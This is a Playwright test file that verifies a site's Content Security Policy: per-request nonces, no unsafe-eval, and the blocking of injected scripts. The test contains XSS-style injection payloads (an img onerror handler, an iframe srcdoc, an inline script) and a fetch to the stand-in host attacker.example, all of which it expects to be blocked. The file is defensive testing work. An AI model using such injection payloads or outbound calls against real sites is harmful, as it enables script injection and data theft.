import { expect, test } from '@playwright/test';

const PAGES = ['/', '/login', '/docs', '/docs/api', '/checkout', '/pay/missing', '/dashboard'];

test('pages run only their own scripts', async ({ page }) => {
  const refused: string[] = [];
  page.on('console', (message) => {
    if (/content security policy/i.test(message.text())) refused.push(message.text());
  });
  const numbers = new Set<string>();
  for (const path of PAGES) {
    const response = await page.goto(path);
    const policy = response!.headers()['content-security-policy'] ?? '';
    numbers.add(/'nonce-([^']+)'/.exec(policy)![1]!);
    expect(policy).not.toContain('unsafe-eval');
    await page.waitForLoadState('networkidle');
  }
  expect(refused, 'our own pages follow the policy').toEqual([]);
  expect(numbers.size, 'every visit gets a new number').toBe(PAGES.length);

  // What an attacker would try, if a page ever let text through as HTML.
  await page.goto('/');
  const ran = await page.evaluate(async () => {
    const image = document.createElement('div');
    image.innerHTML = '<img src="data:," onerror="window.stolen = true">';
    const script = document.createElement('div');
    script.innerHTML = '<iframe srcdoc="<script>parent.stolen = true</script>"></iframe>';
    document.body.append(image, script);
    const inline = document
      .createRange()
      .createContextualFragment('<script>window.stolen = true</script>');
    document.body.append(inline);
    await new Promise((done) => setTimeout(done, 500));
    return 'stolen' in window;
  });
  expect(ran).toBe(false);
  const sent = await page.evaluate(() =>
    fetch('https://attacker.example/', { mode: 'no-cors' }).then(
      () => 'sent',
      () => 'refused',
    ),
  );
  expect(sent).toBe('refused');
});

test('a saved theme is there before the page is drawn', async ({ page }) => {
  await page.goto('/');
  await page.getByRole('button', { name: 'Dark' }).click();
  await page.reload({ waitUntil: 'commit' });
  await expect(page.locator('html')).toHaveAttribute('data-theme', 'dark');
});
